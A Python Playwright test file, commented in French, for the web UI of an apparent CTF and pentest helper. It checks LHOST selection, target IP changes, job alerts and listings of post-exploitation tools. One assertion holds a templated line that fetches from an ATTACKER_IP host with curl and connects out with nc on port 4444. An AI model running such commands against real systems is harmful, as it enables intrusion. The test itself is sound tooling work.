"""Confort en CTF : LHOST choisi une fois, alerte, nouvelle IP de la box, alertes, fichiers et outils."""
import re

from playwright.sync_api import expect


def test_lhost_choisi_une_fois_et_alerte(page, api, target):
    chip, banner = page.locator("#ip-chip"), page.locator("#ip-banner")
    lan = next(a["ip"] for a in api("GET", f"/api/workspaces/{target}/lhost")["addresses"] if a["iface"] == "eth0")
    expect(chip).to_have_text("📡 10.10.14.7")                               # automatique : tun0
    chip.click()
    dlg = page.locator("#dlg-ip")
    dlg.get_by_label("Adresse à utiliser").select_option(lan)
    dlg.get_by_role("button", name="Enregistrer").click()
    expect(chip).to_have_text(f"📡 {lan}")
    assert page.evaluate("fillIp('curl http://ATTACKER_IP:8000/x ; nc LHOST:4444 ; set LHOST ATTACKER_IP')") == \
        f"curl http://{lan}:8000/x ; nc {lan}:4444 ; set LHOST {lan}"
    expect(banner).to_be_hidden()

    api("PATCH", f"/api/workspaces/{target}", {"lhost": "10.10.14.3"})      # ancienne IP du VPN
    page.evaluate("refreshIp()")
    expect(banner).to_contain_text("n'est plus une adresse")
    expect(chip).to_have_text("⚠ 10.10.14.3")
    banner.get_by_role("button", name="Utiliser 10.10.14.7").click()
    expect(chip).to_have_text("📡 10.10.14.7")
    expect(banner).to_be_hidden()


def test_la_box_change_d_ip(page, target):
    page.locator("#target-edit").click()
    dlg = page.locator("#dlg-ip")
    dlg.get_by_label("Nouvelle adresse").fill("127.0.0.2")
    dlg.get_by_role("button", name="Changer l'adresse").click()
    expect(page.locator("#ws-info")).to_contain_text("127.0.0.2")
    assert page.evaluate("[S.state.target, S.state.scope]") == ["127.0.0.2", ["127.0.0.2"]]


def test_alertes(page, target):
    job = "{id: 'x', tool_name: 'Nmap', workspace: 'box', status: '%s', started: 0, ended: %d}"
    page.locator("body").click()
    page.evaluate(f"alertJob({job % ('running', 0)}); alertJob({job % ('done', 5)})")
    assert page.evaluate("ALERT.sent") == []                                  # court : tu regardais
    page.evaluate(f"alertJob({job % ('running', 0)}); alertJob({job % ('done', 90)})")
    assert page.evaluate("ALERT.sent") == ["✓ Nmap est fini (box)"]
    page.evaluate("document.hasFocus = () => false; alertUser('🐚 Shell reçu (box)')")
    assert page.title().startswith("(1) 🐚 Shell reçu (box)")
    page.locator("#alerts-btn").click()
    expect(page.locator("#alerts-btn")).to_have_text("🔕")
    page.evaluate("alertUser('rien')")
    assert "rien" not in page.evaluate("ALERT.sent")
    assert page.title() == "ChocoScan" or not page.title().startswith("(")
    page.locator("#alerts-btn").click()


def test_post_exploitation_et_nouveaux_outils(page, target):
    page.evaluate("goTab('post')")
    expect(page.locator("#extra")).to_contain_text("Rapatrier un fichier")
    for tab, names in {"post": ["Lire SAM et SYSTEM", "WES-NG"], "pivot": ["Relais de port", "Tunnel SSH distant"],
                       "exploits": ["Commix", "Dalfox", "JWT"], "osint": ["Whois", "Sherlock"]}.items():
        page.evaluate(f"goTab('{tab}')")
        absent = page.locator("#tool-more details").first       # les outils absents de la machine sont repliés
        if absent.count() and absent.get_attribute("open") is None:
            absent.locator("summary").click()
        for name in names:
            expect(page.locator("#tool-grid, #tool-more").get_by_text(name, exact=False).first).to_be_attached()


def test_la_date_de_la_version_est_a_cote_du_logo(page, target):
    shown = page.locator("#version")
    expect(shown).to_have_text(re.compile(r"^v2 · \d{1,2}(er)? \S+$"))
    expect(shown).to_have_attribute("title", re.compile(r"^Version du .+ 20\d\d \([0-9a-f]{7}\)\. .*chocoscan update"))
    page.set_viewport_size({"width": 390, "height": 844})                   # téléphone : le logo a sa ligne
    logo, button = page.locator(".brand").bounding_box(), page.locator("#overview-btn").bounding_box()
    assert button["y"] >= logo["y"] + logo["height"] and logo["width"] > 300
